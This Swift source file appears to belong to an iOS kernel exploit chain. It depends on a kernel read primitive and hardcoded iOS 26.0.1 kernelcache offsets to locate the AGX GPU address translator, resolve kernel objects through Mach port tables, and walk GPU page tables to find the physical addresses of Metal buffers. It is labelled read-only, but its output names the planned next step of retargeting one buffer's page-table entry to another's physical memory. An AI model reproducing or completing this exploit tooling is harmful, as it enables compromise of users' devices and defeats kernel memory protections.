import Foundation
import Metal
import Darwin

/// Read-only AGXUAT page-table probe.
///
/// Finds the live `AGXUnifiedAddressTranslator` singleton in `com.apple.AGXG15P`
/// and walks its L1/L2/L3 tables for the GPU virtual address of two 16 KB Metal
/// buffers. It prints the L3 PTE, its output physical address and the valid
/// bits. It never writes a PTE.
///
/// Static addresses are from the iOS 26.0.1 (23A355) kernelcache AGX kext and
/// are slid at runtime with `kernel_slide` (kernel_base - 0xfffffff007004000):
///
///   AGXUnifiedAddressTranslator class size      0x498
///   gAGXUnifiedAddressTranslator (singleton)    0xfffffff00ab0d388
///   instance vtable address point               0xfffffff007b1e840 (PAC-signed)
///   fGartTables                                 this + 0x28, stride 0x90
///   encodedDummyPTE                             this + 0xb0
///   L1 / L2 ptrs / L3 ptrs                      entry + 0x08 / +0x18 / +0x30
///
/// VA split: page 16 KB, ttbr=bit39, pc=(>>36)&7, pd=(>>25)&0x7ff,
/// pt=(>>14)&0x7ff. PTE output-address mask is 0x000003ffffffc000; the
/// non-output bits are 0xfffffc0000003fff.
final class AGXUATProbe {
    private enum K {
        static let translatorSingleton: UInt64 = 0xfffffff00ab0d388
        static let translatorVTable: UInt64  = 0xfffffff007b1e840
        static let ptrMask: UInt64           = 0x0000_ffff_ffff_ffff
        static let outMask: UInt64           = 0x0000_03ff_ffff_c000
        static let pageSize: UInt64          = 0x4000
        static let pageMask: UInt64          = 0x3fff
        static let gartOff: UInt64           = 0x28
        static let gartStride: UInt64        = 0x90
        static let dummyPTEOff: UInt64       = 0xb0
        static let l1Off: UInt64             = 0x08
        static let l2PtrsOff: UInt64         = 0x18
        static let l3PtrsOff: UInt64         = 0x30
        static let initializedByteOff: UInt64 = 0x160
        static let featureFlag: UInt64       = 0xfffffff00ab0d0f0
        static let acceleratorHolderOff: UInt64 = 0x2e8
        static let holderTranslatorOff: UInt64 = 0x18
        static let markerA: UInt32           = 0xA6C0FFEE
        static let markerB: UInt32           = 0xB6C0FFEE
    }

    private struct PTEInfo {
        var va: UInt64 = 0
        var ttbr: UInt64 = 0
        var pc: UInt64 = 0
        var pd: UInt64 = 0
        var pt: UInt64 = 0
        var entry: UInt64 = 0
        var l1ptr: UInt64 = 0
        var l1e: UInt64 = 0
        var l2ptrs: UInt64 = 0
        var l2: UInt64 = 0
        var l2e: UInt64 = 0
        var l3ptrs: UInt64 = 0
        var l3tab: UInt64 = 0
        var l3: UInt64 = 0
        var pte: UInt64 = 0
        var dummy: UInt64 = 0

        var outPA: UInt64 { pte & K.outMask }
        var valid: Bool { (pte & 1) != 0 }
        var aligned: Bool { (outPA & K.pageMask) == 0 }
        var plausible: Bool { outPA != 0 && outPA < 0x10_0000_0000 }
        var mapped: Bool { pte != dummy && outPA != 0 }
    }

    private let emit: (String) -> Void

    private typealias IOServiceMatchingFn = @convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?
    private typealias IOServiceGetMatchingServiceFn = @convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32
    private typealias MachPortKobjectFn = @convention(c) (UInt32, UInt32,
                                                          UnsafeMutablePointer<UInt32>?,
                                                          UnsafeMutablePointer<UInt64>?) -> Int32

    private var iokitHandle: UnsafeMutableRawPointer?
    private var ioServiceMatching: IOServiceMatchingFn?
    private var ioServiceGetMatchingService: IOServiceGetMatchingServiceFn?
    private var machPortKobject: MachPortKobjectFn?

    init(emit: @escaping (String) -> Void) {
        self.emit = emit
    }

    // MARK: - public entry

    /// Runs synchronously on the caller's queue. Call from a background queue:
    /// every kernel read blocks.
    func run() {
        emit("AGXUAT probe (READ-ONLY, no PTE writes)")

        guard laramgr.shared.dsready else {
            emit("ERROR: KRW not ready — tap Run Exploit first")
            return
        }

        let kernbase = laramgr.shared.kernbase != 0 ? laramgr.shared.kernbase : ds_get_kernel_base()
        let slide = laramgr.shared.kernslide != 0 ? laramgr.shared.kernslide : ds_get_kernel_slide()
        emit(String(format: "kernbase=0x%llx slide=0x%llx", kernbase, slide))

        guard let dev = MTLCreateSystemDefaultDevice() else {
            emit("ERROR: no Metal device")
            return
        }
        emit("metal: \(dev.name)")

        guard let queue = dev.makeCommandQueue() else {
            emit("ERROR: no Metal command queue")
            return
        }
        guard let lib = try? dev.makeLibrary(URL: URL(fileURLWithPath: metallibPath())),
              let fn = lib.makeFunction(name: "agxuat_touch"),
              let pso = try? dev.makeComputePipelineState(function: fn) else {
            emit("ERROR: cannot build agxuat_touch pipeline (\(metallibPath()))")
            return
        }

        guard let a = makeBuffer(dev: dev, marker: K.markerA),
              let b = makeBuffer(dev: dev, marker: K.markerB) else {
            emit("ERROR: MTLBuffer allocation failed")
            return
        }

        let vaA = a.gpuAddress
        let vaB = b.gpuAddress
        emit(String(format: "buffer A va=0x%llx len=%llu", vaA, K.pageSize))
        emit(String(format: "buffer B va=0x%llx len=%llu", vaB, K.pageSize))

        // Force the GPU to walk both VAs once so the driver installs the
        // mappings and the translator singleton is initialized.
        if !touch(a, value: K.markerA, queue: queue, pso: pso) {
            emit("WARN: touch A did not complete")
        }
        if !touch(b, value: K.markerB, queue: queue, pso: pso) {
            emit("WARN: touch B did not complete")
        }
        emit(String(format: "CPU read-back A[0]=0x%08x B[0]=0x%08x",
                    a.contents().load(as: UInt32.self),
                    b.contents().load(as: UInt32.self)))

        // The device-init branch in AGXAccelerator::start chooses between the
        // singleton getter and a per-device factory based on a feature flag.
        // Try both: the singleton global, then AGXAccelerator+0x2e8 -> +0x18.
        let expected = (K.translatorVTable &+ slide) & K.ptrMask
        emit(String(format: "expected vptr masked=0x%llx", expected))
        let flagAddr = K.featureFlag &+ slide
        emit(String(format: "feature flag @0x%llx = 0x%02x", flagAddr, UInt32(kread8(flagAddr))))

        let globalAddr = K.translatorSingleton &+ slide
        let singleton = kread64(globalAddr)
        emit(String(format: "translator global @0x%llx = 0x%llx", globalAddr, singleton))

        var found = validateTranslator(singleton, expected: expected, label: "singleton")
        if found == nil {
            found = locateViaIOKit(expected: expected)
        }
        guard let translator = found else {
            emit("ERROR: no AGXUnifiedAddressTranslator (singleton and IOKit path)")
            emit("VERDICT: PROBE INCOMPLETE (no object; no writes)")
            return
        }
        emit(String(format: "using translator=0x%llx", translator))

        let initByte = kread8(translator &+ K.initializedByteOff)
        let dummy = kread64(translator &+ K.dummyPTEOff)
        emit(String(format: "obj+0x160 init=%u dummyPTE(+0xb0)=0x%llx", UInt32(initByte), dummy))

        let infoA = walk("A", translator: translator, va: vaA)
        let infoB = walk("B", translator: translator, va: vaB)

        if let ia = infoA, let ib = infoB, ia.mapped, ib.mapped {
            emit(String(format: "VERDICT: PTE READ OK — A PA=0x%llx B PA=0x%llx",
                        ia.outPA, ib.outPA))
            emit("Next: A.PTE -> B.PA retarget (not performed; read-only run)")
        } else if infoA != nil || infoB != nil {
            emit("VERDICT: PTE CHAIN READ, but one or both buffers are not mapped")
            emit("Next: confirm buffer residency before any retarget")
        } else {
            emit("VERDICT: PROBE FAILED — L1/L2/L3 chain not walkable")
        }
        emit("READ-ONLY: no PTE was modified")
    }

    // MARK: - Metal

    private func metallibPath() -> String {
        let dir = Bundle.main.privateFrameworksPath
            ?? (Bundle.main.bundlePath + "/Frameworks")
        return dir + "/gpuworker.metallib"
    }

    private func makeBuffer(dev: MTLDevice, marker: UInt32) -> MTLBuffer? {
        let len = Int(K.pageSize)
        guard let buf = dev.makeBuffer(length: len, options: .storageModeShared) else {
            return nil
        }
        let words = buf.contents().bindMemory(to: UInt32.self, capacity: len / 4)
        for i in 0..<(len / 4) {
            words[i] = marker
        }
        return buf
    }

    private func touch(_ buffer: MTLBuffer, value: UInt32,
                       queue: MTLCommandQueue, pso: MTLComputePipelineState) -> Bool {
        guard let cb = queue.makeCommandBuffer(),
              let enc = cb.makeComputeCommandEncoder() else {
            return false
        }
        enc.setComputePipelineState(pso)
        enc.setBuffer(buffer, offset: 0, index: 0)
        var v = value
        withUnsafeBytes(of: &v) { raw in
            enc.setBytes(raw.baseAddress!, length: MemoryLayout<UInt32>.size, index: 1)
        }
        enc.dispatchThreadgroups(MTLSize(width: 1, height: 1, depth: 1),
                                 threadsPerThreadgroup: MTLSize(width: 1, height: 1, depth: 1))
        enc.endEncoding()
        cb.commit()
        cb.waitUntilCompleted()
        return cb.status == .completed
    }

    // MARK: - translator lookup

    private func validateTranslator(_ obj: UInt64, expected: UInt64, label: String) -> UInt64? {
        guard isKernelPtr(obj) else {
            if obj != 0 {
                emit(String(format: "%@: 0x%llx not a kernel pointer", label, obj))
            }
            return nil
        }
        let raw = kread64(obj)
        let masked = raw & K.ptrMask
        emit(String(format: "%@: obj=0x%llx vptr=0x%llx masked=0x%llx %@",
                    label, obj, raw, masked, masked == expected ? "MATCH" : "MISMATCH"))
        return masked == expected ? obj : nil
    }

    private func locateViaIOKit(expected: UInt64) -> UInt64? {
        guard loadIOKit() else {
            emit("IOKit: unavailable")
            return nil
        }
        let names = ["AGXAccelerator", "AGXG15Device", "AGXDevice", "IOGPU"]
        for name in names {
            guard let matching = name.withCString({ ioServiceMatching?($0) }) else {
                continue
            }
            let service = ioServiceGetMatchingService?(0, matching) ?? 0
            emit(String(format: "IOKit %@: service=0x%x", name, service))
            guard service != 0 else { continue }
            let kobj = resolvePort(service, label: name)
            emit(String(format: "IOKit %@: kobj=0x%llx", name, kobj))
            guard isKernelPtr(kobj) else { continue }
            let holder = canonicalize(kread64(kobj &+ K.acceleratorHolderOff))
            emit(String(format: "IOKit %@: holder(+0x2e8)=0x%llx", name, holder))
            if isKernelPtr(holder) {
                let inner = canonicalize(kread64(holder &+ K.holderTranslatorOff))
                if let t = validateTranslator(inner, expected: expected,
                                              label: "IOKit \(name) holder+0x18") {
                    return t
                }
                if let t = validateTranslator(holder, expected: expected,
                                              label: "IOKit \(name) holder") {
                    return t
                }
            }
            if let t = validateTranslator(kobj, expected: expected, label: "IOKit \(name) kobj") {
                return t
            }
        }
        return nil
    }

    private func resolvePort(_ name: UInt32, label: String) -> UInt64 {
        emit(String(format: "%@: ipc offs task=0x%x table=0x%x obj=0x%x kobj=0x%x size=0x%x",
                    label, off_task_itk_space, off_ipc_space_is_table,
                    off_ipc_entry_ie_object, off_ipc_port_ip_kobject,
                    sizeof_ipc_entry))

        // Preferred: the kernel returns ip_kobject for a port name directly.
        if loadMachPortKobject(), let fn = machPortKobject {
            var type: UInt32 = 0
            var object: UInt64 = 0
            let kr = fn(mach_task_self_, name, &type, &object)
            emit(String(format: "%@: mach_port_kobject kr=%d type=0x%x object=0x%llx",
                        label, kr, type, object))
            if kr == 0 && isKernelPtr(object) {
                return object
            }
        }

        // Modern XNU has no radix tree here: MACH_PORT_INDEX(name) = name >> 8
        // (the low byte is the generation), and is_table[index] is the entry.
        let index = UInt64(name >> 8)
        guard index != 0, index < 0x1000000 else {
            emit(String(format: "%@: bad port index 0x%llx (name=0x%x)", label, index, name))
            return 0
        }
        guard off_task_itk_space != 0, off_ipc_space_is_table != 0,
              off_ipc_port_ip_kobject != 0, sizeof_ipc_entry != 0 else {
            emit("\(label): IPC offsets not initialized")
            return 0
        }
        let task = ds_get_our_task()
        guard isKernelPtr(task) else {
            emit("\(label): bad task")
            return 0
        }
        emit(String(format: "%@: task=0x%llx", label, task))

        var space: UInt64 = 0
        var table: UInt64 = 0
        let primary = canonicalize(kread64(task &+ UInt64(off_task_itk_space)))
        if let t = validateIPCSpace(primary, task: task) {
            space = primary
            table = t
        } else {
            emit(String(format: "%@: task+0x%x=0x%llx not ipc_space; scanning",
                        label, off_task_itk_space, primary))
            var off: UInt64 = 0x280
            while off <= 0x480 {
                if off != UInt64(off_task_itk_space) {
                    let p = canonicalize(kread64(task &+ off))
                    if let t = validateIPCSpace(p, task: task) {
                        space = p
                        table = t
                        emit(String(format: "%@: ipc_space=0x%llx at task+0x%llx",
                                    label, p, off))
                        break
                    }
                }
                off += 8
            }
        }
        guard space != 0, table != 0 else {
            emit("\(label): no ipc_space found in task+0x280..0x480")
            return 0
        }
        var dump = ""
        var dk: UInt64 = 0
        while dk < 0x40 {
            dump += String(format: " %llx", kread64(table &+ dk))
            dk += 8
        }
        emit("\(label): table[0..0x40]:\(dump)")

        // is_table may point at a typed-array header; try the entries at a
        // range of small offsets and accept the first resolved ipc_port.
        var base: UInt64 = 0
        while base <= 0x80 {
            let entry = table &+ base &+ index &* UInt64(sizeof_ipc_entry)
            let object = canonicalize(kread64(entry &+ UInt64(off_ipc_entry_ie_object))) & ~0x7
            if isKernelPtr(object) {
                let kobject = canonicalize(kread64(object &+ UInt64(off_ipc_port_ip_kobject))) & ~0x7
                emit(String(format: "%@: base+0x%llx entry=0x%llx object=0x%llx kobj=0x%llx",
                            label, base, entry, object, kobject))
                if isKernelPtr(kobject) {
                    return kobject
                }
            }
            base += 8
        }
        emit("\(label): no valid ipc_entry for index 0x\(String(index, radix: 16))")
        return 0
    }

    /// Strip a PAC/SMR signature and sign-extend the 48-bit address. Kernel
    /// VAs have bit 47 set, so this restores 0xfffffff0... canonical form.
    private func canonicalize(_ value: UInt64) -> UInt64 {
        let low = value & 0x0000_ffff_ffff_ffff
        if low == 0 { return 0 }
        return (low & 0x0000_8000_0000_0000) != 0
            ? (low | 0xffff_0000_0000_0000)
            : low
    }

    /// An ipc_space self-references its task and has a valid is_table at +0x48.
    private func validateIPCSpace(_ space: UInt64, task: UInt64) -> UInt64? {
        guard isKernelPtr(space) else { return nil }
        var selfRef = false
        var k: UInt64 = 0
        while k < 0x100 {
            if canonicalize(kread64(space &+ k)) == task {
                selfRef = true
                break
            }
            k += 8
        }
        guard selfRef else { return nil }
        let table = canonicalize(kread64(space &+ UInt64(off_ipc_space_is_table))) & ~0x7
        guard isKernelPtr(table) else { return nil }
        return table
    }

    private func loadIOKit() -> Bool {
        if ioServiceMatching != nil { return true }
        guard let handle = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_NOW) else {
            let err = dlerror().map { String(cString: $0) } ?? "unknown"
            emit("IOKit: dlopen failed (\(err))")
            return false
        }
        guard let m = dlsym(handle, "IOServiceMatching"),
              let g = dlsym(handle, "IOServiceGetMatchingService") else {
            emit("IOKit: dlsym failed")
            _ = dlclose(handle)
            return false
        }
        iokitHandle = handle
        ioServiceMatching = unsafeBitCast(m, to: IOServiceMatchingFn.self)
        ioServiceGetMatchingService = unsafeBitCast(g, to: IOServiceGetMatchingServiceFn.self)
        return true
    }

    private func loadMachPortKobject() -> Bool {
        if machPortKobject != nil { return true }
        guard let handle = dlopen("/usr/lib/libSystem.B.dylib", RTLD_NOW) else {
            return false
        }
        guard let sym = dlsym(handle, "mach_port_kobject") else {
            emit("mach_port_kobject: symbol not found")
            return false
        }
        machPortKobject = unsafeBitCast(sym, to: MachPortKobjectFn.self)
        return true
    }

    // MARK: - kernel read / walk

    private func kread64(_ address: UInt64) -> UInt64 {
        ds_kread64(address)
    }

    private func kread8(_ address: UInt64) -> UInt8 {
        ds_kread8(address)
    }

    private func isKernelPtr(_ value: UInt64) -> Bool {
        value != 0 && (value & 0xffff_0000_0000_0000) == 0xffff_0000_0000_0000
    }

    private func hex(_ value: UInt64) -> String {
        String(format: "0x%llx", value)
    }

    private func walk(_ tag: String, translator: UInt64, va: UInt64) -> PTEInfo? {
        var info = PTEInfo()
        info.va = va
        info.ttbr = (va >> 39) & 1
        info.pc = (va >> 36) & 7
        info.pd = (va >> 25) & 0x7ff
        info.pt = (va >> 14) & 0x7ff
        info.entry = translator &+ K.gartOff &+ (info.ttbr &* K.gartStride)
        emit(String(format: "%@: va=%@ off=%@ ttbr=%llu pc=%llu pd=%llu pt=%llu",
                    tag, hex(va), hex(va & K.pageMask),
                    info.ttbr, info.pc, info.pd, info.pt))
        emit(String(format: "%@: entry=%@", tag, hex(info.entry)))

        info.l1ptr = kread64(info.entry &+ K.l1Off)
        guard isKernelPtr(info.l1ptr) else {
            emit(String(format: "%@: ABORT l1ptr=%@ not canonical", tag, hex(info.l1ptr)))
            return nil
        }
        info.l1e = kread64(info.l1ptr &+ (info.pc &* 8))
        emit(String(format: "%@: l1=%@ l1[pc]=%@", tag, hex(info.l1ptr), hex(info.l1e)))
        guard (info.l1e & 1) != 0 else {
            emit(String(format: "%@: ABORT L1[%llu] invalid", tag, info.pc))
            return nil
        }

        info.l2ptrs = kread64(info.entry &+ K.l2PtrsOff)
        guard isKernelPtr(info.l2ptrs) else {
            emit(String(format: "%@: ABORT l2ptrs=%@ not canonical", tag, hex(info.l2ptrs)))
            return nil
        }
        info.l2 = kread64(info.l2ptrs &+ (info.pc &* 8))
        guard isKernelPtr(info.l2) else {
            emit(String(format: "%@: ABORT l2=%@ not canonical", tag, hex(info.l2)))
            return nil
        }
        info.l2e = kread64(info.l2 &+ (info.pd &* 8))
        emit(String(format: "%@: l2ptrs=%@ l2=%@ l2[pd]=%@",
                    tag, hex(info.l2ptrs), hex(info.l2), hex(info.l2e)))
        guard (info.l2e & 1) != 0 else {
            emit(String(format: "%@: ABORT L2[%llu] invalid", tag, info.pd))
            return nil
        }

        info.l3ptrs = kread64(info.entry &+ K.l3PtrsOff)
        guard isKernelPtr(info.l3ptrs) else {
            emit(String(format: "%@: ABORT l3ptrs=%@ not canonical", tag, hex(info.l3ptrs)))
            return nil
        }
        info.l3tab = kread64(info.l3ptrs &+ (info.pc &* 8))
        guard isKernelPtr(info.l3tab) else {
            emit(String(format: "%@: ABORT l3tab=%@ not canonical", tag, hex(info.l3tab)))
            return nil
        }
        info.l3 = kread64(info.l3tab &+ (info.pd &* 8))
        guard isKernelPtr(info.l3) else {
            emit(String(format: "%@: ABORT l3=%@ not canonical", tag, hex(info.l3)))
            return nil
        }
        info.pte = kread64(info.l3 &+ (info.pt &* 8))
        info.dummy = kread64(translator &+ K.dummyPTEOff)

        emit(String(format: "%@: l3ptrs=%@ l3tab=%@ l3=%@", tag,
                    hex(info.l3ptrs), hex(info.l3tab), hex(info.l3)))
        emit(String(format: "%@: pte=%@ dummy=%@ valid=%u mapped=%@",
                    tag, hex(info.pte), hex(info.dummy),
                    info.valid ? 1 : 0, info.mapped ? "yes" : "no"))
        emit(String(format: "%@: outPA=%@ aligned=%u plausible=%u (pte&nonmask=%@)",
                    tag, hex(info.outPA), info.aligned ? 1 : 0, info.plausible ? 1 : 0,
                    hex(info.pte & 0xffff_fc00_0000_3fff)))
        return info
    }
}
